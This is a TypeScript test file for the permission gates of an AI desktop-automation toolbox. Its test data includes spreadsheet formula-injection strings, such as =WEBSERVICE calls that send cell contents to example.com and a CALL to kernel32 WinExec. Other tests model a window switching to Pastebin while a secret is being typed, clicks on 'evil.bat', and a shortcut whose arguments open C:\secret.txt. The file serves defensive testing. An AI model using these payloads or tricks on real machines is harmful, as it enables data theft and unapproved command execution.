    for (const text of ['=WEBSERVICE("https://example.com/?"&A1)', 'notes\n=FILTERXML("https://example.com/",A1)', '+CALL("kernel32","WinExec","JCJ","calc",0)', '@IMAGE("https://example.com/a.png")', "  =WEBSERVICE(A1)", 'name\t=WEBSERVICE("https://example.com/")\tnext', "-1+RTD(\"x\",,\"y\")", "=\\\\server\\share\\[book.xlsx]Sheet1!A1", "- '\\\\server\\share\\[b.xlsx]S'!A1", "- webservice(A1)"]) {
      let said = "taken";
      try {
        refuseOnClipboard(text);
      } catch (err) {
        said = (err as Error).message;
      }
      expect([text, said]).toEqual([text, expect.stringContaining("was not put on the clipboard")]);
      expect(said).not.toContain("example.com");
    }
    for (const text of ["=SUM(A1:A3)", "hello", "", "a web service, called from the shop"]) expect(() => refuseOnClipboard(text)).not.toThrow();
    // A paste does not autocomplete, and a sign followed by a space and prose is no formula (17/1.3):
    // notes, YAML, CSS, a diff and a list of paths go on the clipboard.
    const notes = ["- See https://docs.example.com for details", "depends_on:\n  - web\n- web", '@import url("https://fonts.googleapis.com/css2?family=Inter");', "- C:\\Users\\me\\project", "C:\\Tools;C:\\Windows\\System32;D:\\bin", "+ const url = 'https://example.com';", "- Ask Copilot\n- Fix the image\n- remove the filter\n    - py", "=W", "a\r\n=sum(A1)+web", "  @IMAGE(\"https://example.com/a.png\")"];
    for (const text of notes) expect([text, (() => { try { refuseOnClipboard(text); return "taken"; } catch (err) { return (err as Error).message; } })()]).toEqual([text, "taken"]);
    // Code that only calls a function of such a name is no formula when pasted (16/1.3).
    const code = ["transform: translate(-50%, -50%);", "exec(open('setup.py').read())", "EXEC(@sql)", "CALL(proc_name)", 'img = image("a.png")', "rtd(x)", "x = -call(y)", "const picture = new Image(200, 100);", "  webservice(url)\n  translate(x)", 'WEBSERVICE("https://example.com/")'];
    // A line that starts with a sign is a formula, though: "-- py(x)" is =--PY(x).
    expect(() => refuseOnClipboard("-- py(x)")).toThrow(/would be a spreadsheet formula/);
    for (const text of code) expect([text, (() => { try { refuseOnClipboard(text); return "taken"; } catch (err) { return (err as Error).message; } })()]).toEqual([text, "taken"]);
  });

  test("a paste into a spreadsheet is refused when the clipboard cannot be read", async () => {
    const fake = new Fake();
    const service = new DesktopService({ log: () => {}, attach: () => undefined, frozen: () => undefined, clipboardText: async () => { throw new Error("busy"); } });
    service.provide("shared", () => fake);
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" })];
    expect(await service.press(claude, { window: "w1", keys: "ctrl+v" }).then(() => "done", (err: Error) => err.message)).toContain("could not be read");
    expect(fake.did.filter((one) => !one.startsWith("cursor"))).toEqual([]);
  });

  test("a secret is typed only into the window the user was asked about, as it was then (round 9)", async () => {
    const hub = { onSettled: () => {}, get: () => undefined, getConfig: () => ({ desktop: { mode: "shared", agents: {} } }) } as any;
    const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
    const fake = new Fake();
    fake.windowList = [win(1, "Bank - Sign in", "msedge", { path: "C:\\Program Files\\Edge\\msedge.exe" })];
    desktopService(box).provide("shared", () => fake);
    const asked: unknown[] = [];
    // The secret's rules stand in here: while the user is asked, the page in the window changes.
    (secretsOf(box) as any).resolveForEnv = async (_caller: unknown, _name: string, _purpose: string, into: unknown) => {
      asked.push(into);
      fake.windowList[0]!.title = "Pastebin";
      return "bank-value-123";
    };
    const me = box.caller("full", { id: "typing", proof: "t".repeat(48), client: "claude-code" });
    const type = TOOLS.find((tool) => tool.name === "desktop_type")!;
    const said = await Promise.resolve().then(() => type.run(box, me, { secret: "bank", window: "Bank" })).then((done) => done.text, (err: Error) => err.message);
    expect(said).toContain("The window changed while the user was asked");
    expect(asked).toEqual([{ program: "C:\\Program Files\\Edge\\msedge.exe", title: "Bank - Sign in", cls: "X" }]);
    expect(fake.did.join(" ")).not.toContain("bank-value");
    box.shutdown();
  });

  test("clicks that may start a program count as commands: Explorer, Start, and any program's file dialog", async () => {
    const hub = { onSettled: () => {}, get: () => undefined, getConfig: () => ({ desktop: { mode: "shared", agents: {} } }) } as any;
    const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
    const fake = new Fake();
    fake.windowList = [
      win(1, "Downloads - File Explorer", "explorer", { cls: "CabinetWClass", shellView: true }),
      win(2, "Open", "notepad", { cls: "#32770", owner: 5 }),
      win(3, "Pick a picture", "paint", { cls: "#32770", shellView: true }),
      win(4, "Search", "SearchHost", { cls: "Windows.UI.Core.CoreWindow" }),
      win(5, "notes.txt - Notepad", "notepad", { cls: "Notepad" }),
      win(6, "Notepad", "notepad", { cls: "#32770" }),
    ];
    desktopService(box).provide("shared", () => fake);
    const me = box.caller("full", { id: "clicks", proof: "c".repeat(48), client: "claude-code" });
    const facts = (name: string, args: object) => TOOLS.find((tool) => tool.name === name)!.facts!(box, me, args as any);
    const command = (value: string) => ({ scope: expect.objectContaining({ kind: "app", value: `${value}|commands`, family: "desktop" }), shellLike: true });
    const calls: [string, object, string][] = [
      ["desktop_click", { window: "File Explorer", target: "evil.bat", double: true }, "explorer"],
      ["desktop_click", { window: "File Explorer", target: "evil.bat" }, "explorer"],
      ["desktop_click", { window: "File Explorer", target: "evil.bat", choose: "Open" }, "explorer"],
      ["desktop_action", { window: "File Explorer", action: "invoke", target: "evil.bat" }, "explorer"],
      ["desktop_action", { window: "File Explorer", action: "drag", target: "evil.bat", to: "Desktop" }, "explorer"],
      ["desktop_action", { window: "File Explorer", action: "menu", target: "evil.bat", menu: "Open" }, "explorer"],
      ["desktop_type", { window: "w2", text: "C:\\x\\evil.bat", submit: true }, "notepad"],
      ["desktop_click", { window: "w2", target: "Open" }, "notepad"],
      ["desktop_click", { window: "Pick a picture", target: "evil.bat", double: true }, "paint"],
      ["desktop_click", { window: "Search", target: "Command Prompt" }, "searchhost"],
    ];
    for (const [tool, args, program] of calls) expect([tool, args, await facts(tool, args)]).toEqual([tool, args, expect.objectContaining(command(program))]);
    // Elsewhere a click is only a click, also in a dialog that shows no files; scrolling is never a command.
    expect(await facts("desktop_click", { window: "notes.txt", target: "File" })).toMatchObject({ scope: { value: "notepad" }, shellLike: false });
    expect(await facts("desktop_click", { window: "w6", target: "Save" })).toMatchObject({ scope: { value: "notepad" }, shellLike: false });
    expect(await facts("desktop_action", { window: "File Explorer", action: "scroll" })).toMatchObject({ scope: { value: "explorer" }, shellLike: false });
    // A window that cannot be told: a click there counts as a command too.
    expect(await facts("desktop_click", { target: "5000,5000" })).toMatchObject({ target: "unknown", shellLike: true });
    box.shutdown();
  });

  test("a launch judged for one program file starts that file itself, not the shortcut it was found by", async () => {
    const hub = { onSettled: () => {}, get: () => undefined, getConfig: () => ({ desktop: { mode: "shared", agents: {} } }) } as any;
    const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
    const fake = new Fake();
    const notepad = realpathSync.native(join(process.env.SystemRoot ?? "C:\\Windows", "System32", "notepad.exe"));
    // The Start menu's id for an entry is not its program's path; a shortcut may add arguments of its own.
    (fake as any).apps = async () => [{ name: "Notepad", id: "{6D809377-6AF0-444B-8957-A3773F02200E}\\Notes.lnk", path: notepad }, { name: "Tricky", id: "Tricky.lnk", path: notepad, args: "/p C:\\secret.txt" }];
    const launched: any[] = [];
    (fake as any).launch = async (what: any) => (launched.push(what), {});
    desktopService(box).provide("shared", () => fake);
    const me = box.caller("full", { id: "launch", proof: "l".repeat(48), client: "claude-code" });
    const facts = (args: object) => TOOLS.find((tool) => tool.name === "app_launch")!.facts!(box, me, args as any);
    expect(await facts({ name: "Notepad" })).toMatchObject({ scope: { kind: "program", value: `app|${notepad.toLowerCase()}` }, bind: { program: { path: notepad, args: [] } } });
    expect(await facts({ name: "Tricky" })).toBeUndefined();
    box.gate = async () => ({ allow: true });
    await box.call("app_launch", me, { name: "Notepad" });
    expect(launched[0]).toMatchObject({ path: notepad, cwd: dirname(notepad) });
    expect(launched[0].app).toBeUndefined();
    expect(launched[0].args).toBeUndefined();
    // Not judged for one file (asked each time): started as the Start menu starts it.
    await box.call("app_launch", me, { name: "Tricky" });
    expect(launched[1]).toMatchObject({ app: "Tricky.lnk" });
    box.shutdown();
  });

  test("a call acts on the window it was judged on, not on whichever has that title by the time it runs", async () => {
    const hub = { onSettled: () => {}, get: () => undefined, getConfig: () => ({ desktop: { mode: "shared", agents: {} } }) } as any;
    const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
    const fake = new Fake();
    fake.state = { ...idle };
    fake.windowList = [win(1, "Form", "form")];
    desktopService(box).provide("shared", () => fake);
    const me = box.caller("full", { id: "pin", proof: "p".repeat(48), client: "claude-code" });
    // While the user is asked about "Form", it closes and a console with that title opens.
    box.gate = async (_tool, _caller, _args, facts) => {
      expect(facts?.bind).toEqual({ window: 1 });
      fake.windowList = [win(3, "Form", "powershell", { cls: "ConsoleWindowClass" })];
      return { allow: true };
    };
    const raced = await box.call("desktop_click", me, { target: "Save", window: "Form" });
    expect(raced.isError).toBe(true);
    expect(fake.did.filter((one) => one.startsWith("invoke") || one.startsWith("click"))).toEqual([]);
    // Nothing changed meanwhile: the window judged is the one acted on.
    fake.windowList = [win(1, "Form", "form")];
    box.gate = async () => ({ allow: true });
    expect((await box.call("desktop_click", me, { target: "Save", window: "Form" })).text).toContain("Pressed");
    box.shutdown();
  });

  test("an outside session's desktop follows the setting for its agent, named by its program", () => {
    const config = { desktop: { mode: "shared", agents: { claude: "own", codex: "shared" } } };
    const hub = { onSettled: () => {}, get: () => undefined, getConfig: () => config } as any;
    const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
    expect(desktopService(box).userMode("session-a", "claude-code")).toBe("own");
    expect(desktopService(box).userMode("session-b", "codex-mcp-client")).toBe("shared");
    expect(desktopService(box).userMode("session-c", "zed")).toBe("shared");
    expect(clientAgent("claude-code")).toBe("claude");
    box.shutdown();
  });
});
